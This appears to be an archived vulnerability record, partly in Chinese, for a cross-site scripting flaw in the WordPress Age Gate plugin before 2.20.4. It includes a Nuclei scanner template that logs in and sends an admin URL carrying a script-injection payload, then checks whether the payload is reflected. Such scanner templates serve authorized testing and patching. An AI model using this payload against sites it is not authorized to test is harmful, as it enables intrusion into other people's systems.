---
title: 'age-gate-xss: WordPress Age Gate <2.20.4 - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Age Gate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/age-gate-xss.yaml
biupoc_url: https://poc.biu.life/ti/fFrpfx9JR4f4eo37RGR4xRD-CaaQc9Ie_aZqDIpgNyrfFM9aM5nriOY-xgzp_OxgSj9o8ffmr3Y75jm9WJBj-EtDuyP15pquqWQtdH3UUUPOLokA
references:
- https://wpscan.com/plugin/age-gate/
- https://scanrepeat.com/vulnerability-database/age-gate-cross-site-scripting
- https://a8cteam5105.wordpress.com/vulnerability/a13148fe-ffc9-4003-a44d-652624ba5535/
- https://mygit.osfipin.com/release/78768129
- https://patchstack.com/database/wordpress/plugin/age-gate/vulnerabilities
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/age-gate
- https://wordpress.org/plugins/age-gate/
---

# age-gate-xss: WordPress Age Gate <2.20.4 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fFrpfx9JR4f4eo37RGR4xRD-CaaQc9Ie_aZqDIpgNyrfFM9aM5nriOY-xgzp_OxgSj9o8ffmr3Y75jm9WJBj-EtDuyP15pquqWQtdH3UUUPOLokA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Age Gate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Age Gate plugin before 2.20.4 contains a cross-site scripting vulnerability. The plugin does not escape some URLs before outputting them back in attributes.

## PoC

```yaml
id: age-gate-xss

info:
  name: WordPress Age Gate <2.20.4 - Cross-Site Scripting
  author: akincibor,daffainfo
  severity: high
  description: |
    WordPress Age Gate plugin before 2.20.4 contains a cross-site scripting vulnerability. The plugin does not escape some URLs before outputting them back in attributes.
  reference:
    - https://wpscan.com/vulnerability/a13148fe-ffc9-4003-a44d-652624ba5535
    - https://wordpress.org/plugins/age-gate/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: xss,authenticated,age-gate,wpscan,wordpress,wp-plugin,wp,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=age-gate&a%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(document.domain)</script>'
          - 'Age Gate Restriction Settings'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100bb92681c24118480600176a1bbf48c7ac3e92c96b679f811f9037a1b7d31cd96022100c5327d766a26e128eeec2e8bb81a9acb4fb2aab2129c806fcb837d98c4fb115b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_age-gate-xss-wordpress-age-gate-2-20-4-cross-site-scripting.yaml`](../../pocs/2025/2025_age-gate-xss-wordpress-age-gate-2-20-4-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/age-gate-xss.yaml
- https://wpscan.com/plugin/age-gate/
- https://scanrepeat.com/vulnerability-database/age-gate-cross-site-scripting
- https://a8cteam5105.wordpress.com/vulnerability/a13148fe-ffc9-4003-a44d-652624ba5535/
- https://mygit.osfipin.com/release/78768129
- https://patchstack.com/database/wordpress/plugin/age-gate/vulnerabilities
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/age-gate
- https://wordpress.org/plugins/age-gate/
